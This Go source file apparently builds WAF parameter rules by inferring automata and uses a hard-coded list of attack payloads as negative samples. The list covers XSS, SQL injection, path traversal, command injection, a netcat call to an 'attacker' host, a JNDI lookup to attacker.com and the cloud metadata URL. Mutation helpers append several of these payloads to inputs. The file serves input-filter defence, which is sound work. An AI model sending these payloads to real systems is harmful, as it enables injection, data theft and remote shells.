package rpni

import (
	"hash/fnv"
	"math/rand"
)

// AttackCorpus is a small, curated set of canonical WAF-bypass payloads
// used as universal negative seeds when no domain-specific negatives are
// supplied. The intent is that ANY parameter constraint accepted by the
// inferred DFA must reject every one of these — i.e. the engine cannot
// over-generalise to `[\x20-\x7e]*` or similar permissive bodies.
//
// Kept short and class-diverse rather than exhaustive: each entry
// represents a distinct attack-class shape, and adding more of the same
// shape rarely buys additional discrimination.
var AttackCorpus = []string{
	`<script>alert(1)</script>`,
	`<img src=x onerror=alert(1)>`,
	`javascript:alert(1)`,
	`' OR '1'='1`,
	`1'; DROP TABLE users--`,
	`admin'--`,
	`../../etc/passwd`,
	`..\..\windows\system32`,
	`%2e%2e%2fetc%2fpasswd`,
	`; cat /etc/passwd`,
	`| nc attacker 4444`,
	`$(whoami)`,
	"`id`",
	`${jndi:ldap://attacker.com/x}`,
	`{{7*7}}`,
	`http://169.254.169.254/`,
	`file:///etc/passwd`,
}

// SynthesiseNegatives generates `count` mutations of the supplied
// positive samples. Each mutation is one of a handful of classic attack
// shapes (special-char injection, path traversal prefix, script suffix,
// length-bound violations). The RNG is seeded from the positive set so
// the synthesis is deterministic across runs.
//
// Returned samples are guaranteed:
//   - distinct from each other;
//   - distinct from every positive (so they remain valid negatives);
//   - non-empty (unless positives are exhausted).
//
// `count` is treated as an upper bound; if the deterministic mutation
// space is small, fewer may be returned.
func SynthesiseNegatives(positives []string, count int) []string {
	if count <= 0 || len(positives) == 0 {
		return nil
	}
	rng := rand.New(rand.NewSource(seedFromPositives(positives)))
	seen := make(map[string]struct{}, len(positives)+count)
	for _, v := range positives {
		seen[v] = struct{}{}
	}

	strategies := []func(string, *rand.Rand) string{
		injectSpecialChar,
		prependTraversal,
		appendScriptSuffix,
		truncateAggressive,
		lengthenAggressive,
	}

	var out []string
	attempts := 0
	maxAttempts := count * 8
	for len(out) < count && attempts < maxAttempts {
		attempts++
		base := positives[rng.Intn(len(positives))]
		strat := strategies[rng.Intn(len(strategies))]
		candidate := strat(base, rng)
		if candidate == "" {
			continue
		}
		if _, dup := seen[candidate]; dup {
			continue
		}
		seen[candidate] = struct{}{}
		out = append(out, candidate)
	}
	return out
}

func seedFromPositives(positives []string) int64 {
	h := fnv.New64a()
	for _, v := range positives {
		h.Write([]byte(v))
		h.Write([]byte{0})
	}
	return int64(h.Sum64())
}

var specialChars = []byte{'\'', '"', '<', '>', '`', '\\', ' ', '\x00', '\n'}

func injectSpecialChar(s string, rng *rand.Rand) string {
	if s == "" {
		return string(specialChars[rng.Intn(len(specialChars))])
	}
	pos := rng.Intn(len(s) + 1)
	c := specialChars[rng.Intn(len(specialChars))]
	return s[:pos] + string(c) + s[pos:]
}

func prependTraversal(s string, _ *rand.Rand) string {
	return "../../" + s
}

func appendScriptSuffix(s string, rng *rand.Rand) string {
	suffixes := []string{`<script>alert(1)</script>`, `' OR 1=1--`, `${jndi:ldap://x/y}`}
	return s + suffixes[rng.Intn(len(suffixes))]
}

func truncateAggressive(s string, _ *rand.Rand) string {
	// Empty string is a valid negative when the constraint requires
	// minimum length; single char often violates char-class constraints.
	return ""
}

func lengthenAggressive(s string, rng *rand.Rand) string {
	if s == "" {
		return ""
	}
	mult := 5 + rng.Intn(10)
	out := make([]byte, 0, len(s)*mult)
	for i := 0; i < mult; i++ {
		out = append(out, s...)
	}
	return string(out)
}
